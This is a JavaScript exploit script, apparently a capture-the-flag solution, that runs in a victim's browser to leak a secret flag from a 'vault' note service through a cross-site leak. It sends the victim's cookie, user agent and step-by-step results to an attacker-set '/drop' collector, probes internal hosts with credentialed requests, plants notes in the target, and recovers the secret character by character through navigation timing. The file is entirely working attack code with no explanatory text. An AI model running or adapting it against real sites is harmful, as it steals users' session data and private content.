(async () => {
  const t0 = Date.now();
  const CFG = window.__CFG__ || {};
  const el = document.getElementById('team');
  const M = el ? el.value : (CFG.M || 'UNKNOWN');
  const LOGS = [];
  let chain = Promise.resolve();
  function now() { return Math.round((Date.now() - t0) / 10) / 100; }
  function log(k, v) {
    try { LOGS.push([now(), k, v]); } catch (e) { LOGS.push([now(), k, 'LOGERR']); }
    chain = chain.then(async () => {
      try { await fetch((CFG.dropBase || '') + '/drop?t=' + M, { method: 'POST', body: JSON.stringify(LOGS) }); } catch (e) {}
    });
  }
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  try {
    log('env', { origin: location.origin, ua: navigator.userAgent, cookie: document.cookie, M, ready: document.readyState });

    let w = null;
    const getPopup = () => {
      if (!w || w.closed) w = window.open('about:blank', '_blank', 'width=320,height=240');
      return w;
    };
    w = getPopup();
    log('popup', !!w);
    if (!w) { await chain; return; }

    // reachability (GET navigations always carry Lax cookies; fetch no-cors just checks connectivity)
    const hosts = CFG.hosts || ['http://vault:3000', 'http://vault.wrapped.local:3001', 'http://vault:3001', 'http://vault.wrapped.local:3000'];
    const reach = {};
    for (const h of hosts) {
      try { const a = Date.now(); await fetch(h + '/', { mode: 'no-cors', credentials: 'include' }); reach[h] = 'ok ' + (Date.now() - a); }
      catch (e) { reach[h] = 'ERR'; }
    }
    log('reach', reach);

    const A = CFG.alphabet || 'abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-';
    const ORDER = 'etaoinshrdlucmfwypvbgkqjxz_0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ{}-';
    const hostOrder = hosts.filter((h) => reach[h] && reach[h].startsWith('ok'));
    if (!hostOrder.length) { log('nohost', reach); await chain; return; }

    let orc = GWOracle.makeOracle({ vault: hostOrder[0], alphabet: A, getPopup, navWait: (CFG.waits && CFG.waits.navWait) || 250, backWait: (CFG.waits && CFG.waits.backWait) || 120, settleWait: (CFG.waits && CFG.waits.settleWait) || 40, log: (m) => log('lib', m) });
    orc.ensureCover();
    log('coverInfo', { notes: orc.notes().length, anomalies: orc.anomalous().size });

    // calibrate against the first reachable host
    let cal = null;
    try {
      const w0 = getPopup();
      let lo = 14000, hi = 16800;
      let d0 = await orc.measure('~', lo, w0);
      if (d0 !== 3) { lo = 15000; hi = 16500; d0 = await orc.measure('~', lo, w0); }
      log('cal_start', { lo, d0 });
      if (d0 === 3) {
        while (hi - lo > 1) {
          const mid = (lo + hi) >> 1;
          const d = await orc.measure('~', mid, w0);
          if (d === 3) lo = mid; else hi = mid;
        }
        cal = lo;
      }
    } catch (e) { log('cal_err', String(e)); }
    log('cal', cal);
    if (!cal) { await chain; return; }
    orc.setPad(cal, 1);

    // marker test: 3 notes containing '~' -> if cookie lands in flag session, q='~' body = 4095 + flag -> 4-hex -> delta 2
    let goodHost = null;
    for (const H of hostOrder) {
      try {
        orc = GWOracle.makeOracle({ vault: H, alphabet: A, getPopup, navWait: (CFG.waits && CFG.waits.navWait) || 250, backWait: (CFG.waits && CFG.waits.backWait) || 120, settleWait: (CFG.waits && CFG.waits.settleWait) || 40, log: (m) => log('lib', m) });
        orc.setPad(cal, 1);
        const tag = 'marker' + Math.floor(Math.random() * 1e6);
        for (let i = 0; i < 3; i++) await orc.inject(('~' + tag + '~').slice(0, 2) + '~'.repeat(700) + tag.slice(0, 50));
        const d = await orc.test('~');
        log('marker', { H, d });
        if (d === 2) { goodHost = H; break; }
      } catch (e) { log('marker_err', { H, e: String(e) }); }
    }
    log('goodHost', goodHost);
    if (!goodHost) { await chain; return; }

    // inject the full cover into the confirmed host
    orc = GWOracle.makeOracle({ vault: goodHost, alphabet: A, getPopup, navWait: (CFG.waits && CFG.waits.navWait) || 250, backWait: (CFG.waits && CFG.waits.backWait) || 120, settleWait: (CFG.waits && CFG.waits.settleWait) || 40, log: (m) => log('lib', m) });
    orc.setPad(cal, 1);
    orc.ensureCover();
    const notes = orc.notes();
    log('inject_start', { host: goodHost, n: notes.length });
    for (let i = 0; i < notes.length; i++) {
      await orc.inject(notes[i]);
      if (i % 200 === 0) log('inject_progress', { i, t: now() });
    }
    log('inject_done', { t: now() });

    // verify: a regular cover trigram should be a miss (3); '~' should hit because of markers+flag (2)
    const regular = 'jji';
    log('verify_miss', { q: regular, d: await orc.test(regular) });
    log('verify_flag', { q: '~', d: await orc.test('~') });

    // extraction
    const cands = CFG.cands || ['fla', 'Fla', 'ctf', 'CTF', 'bac', 'Bac', 'BD{', 'bdc', 'bct', 'htb', 'HTB', 'p1c', 'pco', 'vau', 'Vau', 'wra', 'Wra', 'gif', 'Gif', 'you', 'You', 'the', 'The'];
    let prefix = null;
    for (const c of cands) {
      const d = await orc.test(c);
      log('boot', { c, d });
      if (d === 2) { prefix = c; break; }
    }
    log('prefix', prefix);
    if (!prefix) { await chain; return; }

    let p = prefix;
    for (let step = 0; step < 80; step++) {
      let hit = null, trace = [];
      for (const c of ORDER) {
        const q = p.slice(-2) + c;
        if (orc.anomalous().has(q)) { trace.push([q, 'X']); continue; }
        const d = await orc.test(q);
        trace.push([q, d]);
        if (d === 2) { hit = c; break; }
      }
      log('step', { p, hit, tried: trace.length, trace: trace.slice(-4) });
      if (!hit) break;
      p += hit;
      if (hit === '}') break;
    }
    log('final', p);
    await chain;
  } catch (e) {
    log('fatal', String(e && e.stack || e));
  }
})()
